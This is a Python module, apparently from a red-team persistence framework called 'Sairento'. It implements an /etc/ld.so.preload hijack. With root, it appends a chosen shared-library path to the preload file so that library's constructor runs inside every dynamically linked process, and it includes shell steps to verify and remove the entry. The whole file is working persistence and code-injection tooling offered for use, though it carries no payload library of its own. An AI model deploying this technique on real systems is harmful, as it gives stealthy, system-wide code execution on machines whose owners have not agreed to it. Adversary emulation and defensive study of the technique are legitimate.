"""Linux /etc/ld.so.preload dynamic linker hijack."""

from __future__ import annotations

from typing import Dict, List

from ..base import SairentoTechnique, name_param, no_quotes_newlines
from ...core.models import Param, ShellStep, Step

PRELOAD_FILE = "/etc/ld.so.preload"


class LdPreloadTechnique(SairentoTechnique):
    id = "linux-ld-preload"
    name = "ld.so.preload hijack (root)"
    platform = "linux"
    privilege = "root"
    difficulty = 1
    summary = (
        "Adds a shared library path to /etc/ld.so.preload so the loader maps it into every "
        "dynamically linked process; the library's constructor runs the payload."
    )
    params = [
        name_param(),
        Param(
            "payload",
            "Shared library path",
            default="/tmp/sairento.so",
            help="Absolute path to a .so whose constructor runs in every dynamic process",
            required=True,
        ),
    ]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        errors = no_quotes_newlines(params, ["payload"])
        value = (params.get("payload") or "").strip()
        if value and not value.startswith("/"):
            errors.append("parameter 'payload' must be an absolute path to a .so")
        return errors

    def install_steps(self, ctx, params) -> List[Step]:
        payload = params["payload"].strip()
        return [
            ShellStep(
                f'grep -qxF "{payload}" {PRELOAD_FILE} 2>/dev/null '
                f'|| printf \'%s\\n\' "{payload}" >> {PRELOAD_FILE}',
                "Add library to /etc/ld.so.preload",
            )
        ]

    def remove_steps(self, ctx, params) -> List[Step]:
        payload = params["payload"].strip()
        return [
            ShellStep(
                f'if [ -f {PRELOAD_FILE} ]; then grep -vxF "{payload}" {PRELOAD_FILE} '
                f"> {PRELOAD_FILE}.sairento.tmp; mv {PRELOAD_FILE}.sairento.tmp {PRELOAD_FILE}; fi",
                "Remove library line from /etc/ld.so.preload",
            )
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        payload = params["payload"].strip()
        return [
            ShellStep(
                f'grep -qxF "{payload}" {PRELOAD_FILE}',
                "Check library present in /etc/ld.so.preload",
            )
        ]